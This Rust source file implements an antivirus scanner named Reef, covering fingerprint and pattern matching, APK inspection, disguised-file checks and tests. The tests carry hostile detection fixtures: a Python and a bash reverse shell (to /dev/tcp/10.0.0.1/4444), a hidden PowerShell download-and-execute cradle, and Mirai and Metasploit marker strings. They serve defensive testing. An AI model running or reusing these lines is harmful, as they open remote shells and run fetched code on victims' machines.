//! Reef: the antivirus engine. Finds known threats by fingerprint and pattern, and unknown ones by
//! what they are able to do. Only certain findings count as malicious; guesses stay "suspicious".
pub mod apk;
pub mod rules;
pub mod vault;
use rules::Rules;
use serde::Serialize;
use sha2::{Digest, Sha256};
use zipkit::Zip;
use std::{collections::{HashMap, HashSet}, fs::{self, File}, io::{self, Read}, os::unix::fs::MetadataExt, path::{Path, PathBuf}, sync::{atomic::{AtomicBool, AtomicU64, Ordering::Relaxed}, Mutex}};

#[derive(Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Debug, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Level { Clean, Suspicious, Malicious }
#[derive(Clone, Copy, PartialEq, Eq, Debug, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Kind { Apk, Zip, Elf, Dex, Script, Text, Other }
impl Kind {
    fn parse(s: &str) -> Option<Kind> { Some(match s { "apk" => Kind::Apk, "zip" => Kind::Zip, "elf" => Kind::Elf, "dex" => Kind::Dex, "script" => Kind::Script, "text" => Kind::Text, _ => return None }) }
}
#[derive(Clone, Debug, Serialize)]
pub struct Report { pub path: PathBuf, pub level: Level, pub name: String, pub why: Vec<String>, pub kind: Kind, pub sha256: String, pub size: u64, pub package: String }

/// Kept scrambled in the program: a scanner that carries malware patterns in the clear reports itself.
static BUILTIN: [u8; RULES.len()] = { let mut o = [0u8; RULES.len()]; let mut i = 0; while i < o.len() { o[i] = RULES[i] ^ KEY ^ i as u8; i += 1; } o };
const RULES: &[u8] = include_bytes!("../rules/builtin.rules");
const KEY: u8 = 0xA7;
fn builtin() -> String { let k = std::hint::black_box(KEY); String::from_utf8(std::hint::black_box(&BUILTIN).iter().enumerate().map(|(i, b)| b ^ k ^ i as u8).collect()).unwrap() }
/// Contents inspected per file. The fingerprint always covers the whole file.
const DEEP: u64 = 256 << 20;
const WINDOW: usize = 1 << 20;

type Key = (u64, u64, i64, i64, u64);
pub struct Scanner { rules: Rules, bad: Vec<[u8; 32]>, trusted: Mutex<HashSet<[u8; 32]>>, cache: Mutex<HashMap<Key, Level>> }

fn unhex(s: &str) -> Option<[u8; 32]> {
    let mut o = [0; 32];
    if s.len() != 64 || !s.is_ascii() { return None; }
    for (i, b) in o.iter_mut().enumerate() { *b = u8::from_str_radix(&s[i * 2..i * 2 + 2], 16).ok()?; }
    Some(o)
}
pub fn hex(b: &[u8]) -> String { b.iter().map(|x| format!("{x:02x}")).collect() }

impl Scanner {
    /// `dir` may hold extra `*.rules`, lists of bad fingerprints in `*.sha256` and `trusted.txt`.
    pub fn new(dir: Option<&Path>) -> Result<Scanner, String> {
        let (mut src, mut bad, mut trusted) = (vec![builtin()], vec![], HashSet::new());
        for e in dir.and_then(|d| fs::read_dir(d).ok()).into_iter().flatten().flatten() {
            let (p, n) = (e.path(), e.file_name().to_string_lossy().into_owned());
            let Ok(t) = fs::read_to_string(&p) else { continue };
            let list = || t.lines().filter_map(|l| unhex(l.split([' ', ',', '\t']).next()?.trim_matches('"')));
            if n == "trusted.txt" { trusted.extend(list()); } else if n.ends_with(".sha256") { bad.extend(list()); }
            // A broken update must not take the built-in protection down with it.
            else if n.ends_with(".rules") && Rules::parse(&[&t]).is_ok() { src.push(t); }
        }
        bad.sort_unstable(); bad.dedup();
        Ok(Scanner { rules: Rules::parse(&src.iter().map(|s| &s[..]).collect::<Vec<_>>())?, bad, trusted: Mutex::new(trusted), cache: Default::default() })
    }
    pub fn counts(&self) -> (usize, usize) { (self.rules.len(), self.bad.len()) }

    pub fn scan(&self, path: &Path) -> io::Result<Report> { self.scan_file(File::open(path)?, path) }

    /// Stop reporting a file the user says is fine.
    pub fn trust(&self, sha256: &str) -> bool { let Some(h) = unhex(sha256) else { return false }; self.trusted.lock().unwrap().insert(h); self.cache.lock().unwrap().clear(); true }

    /// Verdict only, remembered until the file changes.
    pub fn quick(&self, f: File, path: &Path) -> io::Result<(Level, Option<Report>)> {
        let m = f.metadata()?;
        let k = (m.dev(), m.ino(), m.mtime(), m.mtime_nsec(), m.size());
        if let Some(l) = self.cache.lock().unwrap().get(&k) { return Ok((*l, None)); }
        let r = self.scan_file(f, path)?;
        let mut c = self.cache.lock().unwrap();
        if c.len() > 50_000 { c.clear(); }
        c.insert(k, r.level);
        Ok((r.level, Some(r)))
    }

    pub fn scan_file(&self, mut f: File, path: &Path) -> io::Result<Report> {
        let meta = f.metadata()?;
        let mut r = Report { path: path.into(), level: Level::Clean, name: String::new(), why: vec![], kind: Kind::Other, sha256: String::new(), size: meta.len(), package: String::new() };
        if !meta.is_file() || meta.len() == 0 { return Ok(r); }
        let (mut hash, mut hits, mut buf, mut keep, mut done) = (Sha256::new(), HashSet::new(), vec![0; WINDOW], 0usize, 0u64);
        let mut head = vec![];
        loop {
            let n = f.read(&mut buf[keep..])?;
            if n == 0 { break; }
            if done == 0 { head = buf[..n.min(4096)].to_vec(); }
            hash.update(&buf[keep..keep + n]);
            if done < DEEP { self.rules.feed(&buf[..keep + n], &mut hits); }
            done += n as u64;
            // Carry the end over so a pattern split across two reads is still found.
            let end = keep + n;
            keep = self.rules.longest.min(end);
            buf.copy_within(end - keep..end, 0);
        }
        let h: [u8; 32] = hash.finalize().into();
        r.sha256 = hex(&h);
        r.kind = kind_of(&head);
        let mut found: Vec<(Level, String, String)> = vec![];
        if self.bad.binary_search(&h).is_ok() { found.push((Level::Malicious, "Known.Threat".into(), "Its fingerprint is on the list of known malware.".into())); }
        let eicar = ["X5O!P%@AP[4\\PZX54(P^)7CC)7}$", "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"].concat();
        if meta.len() <= 128 && head.starts_with(eicar.as_bytes()) { found.push((Level::Malicious, "Test.EICAR".into(), "The harmless file used to test antivirus apps.".into())); }

        if r.kind == Kind::Zip {
            if let Ok(mut z) = Zip::open(path) {
                if z.find("AndroidManifest.xml").is_some() {
                    r.kind = Kind::Apk;
                    let (m, fs) = apk::inspect(&mut z);
                    if let Some(m) = m { r.package = m.package; }
                    let pts: u32 = fs.iter().map(|f| f.points).sum();
                    let level = if fs.iter().any(|f| f.exploit) { Level::Malicious } else { Level::Suspicious };
                    if pts >= 40 { for f in fs { found.push((level, if level == Level::Malicious { "Android.Exploit" } else { "Android.Risky" }.into(), f.why)); } }
                }
                self.inside(&mut z, &mut hits);
            }
        } else if r.kind == Kind::Dex && Zip::open(path).is_ok_and(|z| z.prefix > 0 && z.find("AndroidManifest.xml").is_some()) {
            found.push((Level::Malicious, "Android.Janus".into(), "Code is glued to the front of a signed app, a known way to hijack updates.".into()));
        }
        let name = path.file_name().unwrap_or_default().to_string_lossy().to_lowercase();
        let ext: Vec<&str> = name.rsplit('.').take(3).collect();
        let runs = matches!(r.kind, Kind::Apk | Kind::Elf | Kind::Dex | Kind::Script);
        const SAFE: &[&str] = &["jpg", "jpeg", "png", "gif", "webp", "mp3", "mp4", "mkv", "pdf", "doc", "docx", "xls", "xlsx", "txt"];
        if runs && SAFE.contains(&ext[0]) { found.push((Level::Suspicious, "Disguised.File".into(), format!("Pretends to be a .{} file but is a program.", ext[0]))); }
        if ext.len() == 3 && ["apk", "sh", "exe"].contains(&ext[0]) && SAFE.contains(&ext[1]) { found.push((Level::Suspicious, "Disguised.Name".into(), format!("Named to look like a .{} file.", ext[1]))); }
        found.extend(self.rules.verdicts(r.kind, &hits));
        if self.trusted.lock().unwrap().contains(&h) { return Ok(r); }
        if let Some(top) = found.iter().max_by_key(|f| f.0).cloned() {
            (r.level, r.name) = (top.0, top.1);
            r.why = found.into_iter().map(|f| f.2).collect();
        }
        Ok(r)
    }
    fn inside(&self, z: &mut Zip, hits: &mut HashSet<usize>) {
        let mut left = DEEP;
        for e in z.entries.clone() {
            let n = e.name.to_lowercase();
            // Pictures and sound cannot run; everything that can is unpacked in a stream.
            if e.size == 0 || e.method == 0 && !n.ends_with(".dex") && !n.ends_with(".so") || [".png", ".webp", ".jpg", ".ogg", ".mp3", ".mp4", ".ttf"].iter().any(|x| n.ends_with(x)) { continue; }
            let Ok(mut rd) = z.reader(&e) else { continue };
            let (mut buf, mut keep) = (vec![0; 256 << 10], 0);
            while left > 0 {
                let Ok(n) = rd.read(&mut buf[keep..]) else { break };
                if n == 0 { break; }
                left = left.saturating_sub(n as u64);
                let end = keep + n;
                self.rules.feed(&buf[..end], hits);
                keep = self.rules.longest.min(end);
                buf.copy_within(end - keep..end, 0);
            }
        }
    }

    /// Scan everything under `roots` on all cores. Links are never followed.
    pub fn scan_tree(&self, roots: &[PathBuf], p: &Progress) -> Vec<Report> {
        let mut files = vec![];
        let mut dirs = roots.to_vec();
        while let Some(d) = dirs.pop() {
            if p.stop.load(Relaxed) { break; }
            if d.is_file() { files.push(d); continue; }
            for e in fs::read_dir(&d).into_iter().flatten().flatten() {
                match e.file_type() { Ok(t) if t.is_dir() => dirs.push(e.path()), Ok(t) if t.is_file() => files.push(e.path()), _ => {} }
            }
            p.total.store(files.len() as u64, Relaxed);
        }
        let (next, out) = (AtomicU64::new(0), Mutex::new(vec![]));
        std::thread::scope(|s| for _ in 0..std::thread::available_parallelism().map_or(2, |n| n.get()).min(8) {
            s.spawn(|| loop {
                let Some(f) = files.get(next.fetch_add(1, Relaxed) as usize) else { return };
                if p.stop.load(Relaxed) { return; }
                *p.now.lock().unwrap() = f.to_string_lossy().into_owned();
                match self.scan(f) { Ok(r) => { p.bytes.fetch_add(r.size, Relaxed); if r.level > Level::Clean { p.found.fetch_add(1, Relaxed); out.lock().unwrap().push(r); } } Err(_) => { p.skipped.fetch_add(1, Relaxed); } }
                p.done.fetch_add(1, Relaxed);
            });
        });
        let mut o = out.into_inner().unwrap();
        o.sort_by(|a, b| b.level.cmp(&a.level).then(a.path.cmp(&b.path)));
        o
    }
}
#[derive(Default)]
pub struct Progress { pub total: AtomicU64, pub done: AtomicU64, pub bytes: AtomicU64, pub found: AtomicU64, pub skipped: AtomicU64, pub now: Mutex<String>, pub stop: AtomicBool }

fn kind_of(h: &[u8]) -> Kind {
    if h.starts_with(b"\x7fELF") { Kind::Elf } else if h.starts_with(b"dex\n") { Kind::Dex } else if h.starts_with(b"PK\x03\x04") { Kind::Zip } else if h.starts_with(b"#!") { Kind::Script }
    else if !h.contains(&0) && std::str::from_utf8(&h[..h.len().saturating_sub(4)]).is_ok() { Kind::Text } else { Kind::Other }
}
/// Bits of randomness per byte. Encrypted data sits just under 8.
pub fn entropy(b: &[u8]) -> f64 {
    let mut c = [0u32; 256];
    b.iter().for_each(|&x| c[x as usize] += 1);
    c.iter().filter(|&&n| n > 0).map(|&n| { let p = n as f64 / b.len() as f64; -p * p.log2() }).sum()
}

#[cfg(test)]
mod tests {
    use super::*;
    fn tmp(n: &str) -> PathBuf { let p = std::env::temp_dir().join(format!("reef-{n}-{}", std::process::id())); let _ = fs::remove_dir_all(&p); fs::create_dir_all(&p).unwrap(); p }
    fn eicar() -> String { ["X5O!P%@AP[4\\PZX54(P^)7CC)7}$", "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"].concat() }

    #[test]
    fn finds_threats_and_leaves_normal_files_alone() {
        let d = tmp("scan");
        let w = |n: &str, b: &[u8]| { fs::write(d.join(n), b).unwrap(); d.join(n) };
        let s = Scanner::new(None).unwrap();
        let lv = |p: &Path| { let r = s.scan(p).unwrap(); (r.level, r.name) };
        assert_eq!(lv(&w("e", eicar().as_bytes())), (Level::Malicious, "Test.EICAR".into()));
        assert_eq!(lv(&w("shell.py", b"import socket, os, pty\ns = socket.socket()\nos.dup2(s.fileno(), 0); os.dup2(s.fileno(), 2); pty.spawn('sh')\n")).0, Level::Malicious);
        assert_eq!(lv(&w("server.py", b"import socket\ns = socket.socket()\ns.bind(('', 80))\n")).0, Level::Clean);
        assert_eq!(lv(&w("get.ps1", b"powershell -WindowStyle Hidden IEX((New-Object Net.WebClient).DownloadString('http://x'))\n")).0, Level::Suspicious);
        assert_eq!(lv(&w("notes.txt", b"a normal note about bitcoin")).0, Level::Clean);
        assert_eq!(lv(&w("r.sh", b"#!/bin/sh\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n")).0, Level::Malicious);
        assert_eq!(lv(&w("ok.sh", b"#!/bin/sh\necho hi\ncurl https://example.com -o page\n")).0, Level::Clean);
        assert_eq!(lv(&w("holiday.jpg", b"\x7fELF\x02\x01\x01 whatever \0")).1, "Disguised.File");
        // A pattern that straddles the read window. Written backwards, so this test program does not look like a bot to itself.
        let mut big = vec![b'a'; WINDOW * 2 + 50]; big[..4].copy_from_slice(b"\x7fELF"); big[5] = 0;
        for (i, p) in ["repleHrvd", "yawetaGemoHiewauH"].map(|p| p.bytes().rev().collect::<Vec<u8>>()).iter().enumerate() { let at = WINDOW * (i + 1) - 4 - i * 40; big[at..at + p.len()].copy_from_slice(p); }
        assert_eq!(lv(&w("bot", &big)).1, "Linux.Mirai.Botnet");
        let z = d.join("app.zip");
        fs::create_dir_all(d.join("in")).unwrap(); fs::write(d.join("in/classes.dex"), b"dex\n035\0 .. com/metasploit/stage/Payload").unwrap();
        fs::write(d.join("in/AndroidManifest.xml"), b"\x03\0\x08\0junk").unwrap();
        zipkit::create(&z, &[d.join("in/classes.dex"), d.join("in/AndroidManifest.xml")], |_| true).unwrap();
        assert_eq!(lv(&z), (Level::Malicious, "Android.Metasploit.Stager".into()));
        let p = Progress::default();
        assert_eq!(s.scan_tree(&[d.clone()], &p).iter().filter(|r| r.level == Level::Malicious).count(), 6);
        fs::remove_dir_all(d).unwrap();
    }
    #[test]
    fn fingerprints_trust_and_broken_updates() {
        let d = tmp("db"); let f = d.join("f.bin"); fs::write(&f, b"some program").unwrap();
        let sha = hex(&Sha256::digest(b"some program"));
        fs::write(d.join("feed.sha256"), format!("# feed\n\"{sha}\", \"x\"\n")).unwrap();
        fs::write(d.join("broken.rules"), "rule only-half").unwrap();
        let s = Scanner::new(Some(&d)).unwrap();
        assert_eq!(s.counts().1, 1);
        assert_eq!(s.scan(&f).unwrap().name, "Known.Threat");
        assert_eq!(s.quick(File::open(&f).unwrap(), &f).unwrap().0, Level::Malicious);
        assert!(s.quick(File::open(&f).unwrap(), &f).unwrap().1.is_none(), "second look comes from memory");
        fs::write(d.join("trusted.txt"), &sha).unwrap();
        assert_eq!(Scanner::new(Some(&d)).unwrap().scan(&f).unwrap().level, Level::Clean);
        fs::remove_dir_all(d).unwrap();
    }
    #[test]
    fn hex_rules_with_wildcards() {
        let r = Rules::parse(&["rule T malicious any 1\nx 01 ?? 03 04 05 ?? 07\nwhy t"]).unwrap();
        let hit = |b: &[u8]| { let mut h = HashSet::new(); r.feed(b, &mut h); !r.verdicts(Kind::Other, &h).is_empty() };
        assert!(hit(&[9, 1, 99, 3, 4, 5, 0, 7])); assert!(!hit(&[9, 1, 99, 3, 4, 5, 0, 8])); assert!(!hit(&[3, 4, 5]));
    }
}
#[cfg(test)]
mod itself {
    /// The built scanner must not find its own rules inside itself.
    #[test]
    fn does_not_report_itself() { let s = super::Scanner::new(None).unwrap(); let r = s.scan(&std::env::current_exe().unwrap()).unwrap(); assert!(r.level != super::Level::Malicious || r.name.contains("Test"), "{r:?}"); }
}
